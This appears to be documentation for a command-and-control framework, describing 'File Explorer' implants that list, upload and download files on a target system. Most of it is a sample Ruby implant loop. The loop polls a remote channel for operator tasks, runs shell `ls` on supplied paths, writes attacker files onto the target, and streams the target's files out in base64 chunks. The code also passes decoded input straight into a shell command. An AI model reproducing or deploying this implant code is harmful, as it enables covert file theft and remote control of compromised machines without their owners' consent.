## File Explorers
File explorer implants allow us to perform 3 core functions:

- List files on the target system
- Write files to the target system
- Read files from the target system

File Explorer Implants get their instructions through the same Channel API as C2 Implants. However, File Exlorer implants only have 5 consistent Modules:

- wd - Get current working direcory
- cd - Change working directory
- ls - List folder contents
- up - Upload file to the target
- dl - Download file from the target

Because we may need to transfer large files, data infil/exfil may take multiple calls to our Station. We also want to ensure that we can transfer the data quickly. So, while a File Explorer implant may have a sleep statement to wait an interval for new instructions, we should not slow down the loops responsible for data transfer.

Sample File Explorer Implant Execution Loop:
```ruby
require 'base64'
$pwd = `pwd`
@interval = 5
@channel = Channel.new()
while true
  task = @channel.get_task()
  if (task != '') then
    task_id = verb = task.split(':')[0]
    verb = task.split(':')[1]
    if(verb == 'wd') then
      @channel.task_io("#{task_id}:#{Base64.encode64($pwd)}")
    elsif(verb == 'cd') then
      path = Base64.decode64(task.split(':')[2])
      $pwd = path
      @channel.task_io("#{task_id}:#{Base64.encode64($pwd)}")
    elsif(verb == 'ls') then
      path = task.split(':')[2]
      output = `ls -al "#{Base64.decode64(path)}"`.strip!
      @channel.task_io("#{task_id}:#{Base64.encode64(output)}")
    elsif(verb == 'up') then
      path = Base64.decode64(task.split(':')[2])
      $new_file = File.new(path,'w')
      loop do
        chunk = @channel.task_io("#{task_id}:#{''}")
        if chunk == '' then
          $new_file.close
          break
        end
        $new_file << Base64.decode64(chunk)
      end
      $new_file.close()
    elsif(verb == 'dl') then
      path = Base64.decode64(task.split(':')[2])
      File.open(path).each(nil, 1024) do |chunk|
        @channel.task_io("#{task_id}:#{Base64.encode64(chunk)}")
      end
      @channel.task_io("#{task_id}:")
    end
  end
  sleep @interval
end
```

